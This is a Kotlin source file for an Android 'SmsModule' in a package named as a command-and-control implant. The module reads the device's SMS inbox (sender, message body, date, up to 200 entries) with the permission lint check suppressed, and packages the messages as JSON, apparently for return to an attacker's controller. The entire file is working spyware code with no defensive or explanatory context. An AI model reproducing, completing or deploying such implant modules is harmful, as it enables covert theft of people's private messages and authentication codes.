package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.net.Uri
import kotlinx.serialization.json.*

class SmsModule : Module {
    override val name = "sms"

    @SuppressLint("MissingPermission")
    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        val limit = args["limit"]?.jsonPrimitive?.intOrNull ?: 200
        return try {
            val list = mutableListOf<JsonObject>()
            val cursor = ctx.contentResolver.query(
                Uri.parse("content://sms/inbox"),
                arrayOf("address", "body", "date"), null, null,
                "date DESC")
            cursor?.use {
                while (it.moveToNext() && list.size < limit) {
                    list.add(buildJsonObject {
                        put("address", it.getString(0) ?: "")
                        put("body", it.getString(1) ?: "")
                        put("date", it.getLong(2))
                    })
                }
            }
            buildJsonObject {
                put("status", "ok")
                put("count", list.size)
                put("messages", JsonArray(list))
            }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error")
                put("error", "sms_failed:${t.message}")
            }
        }
    }
}
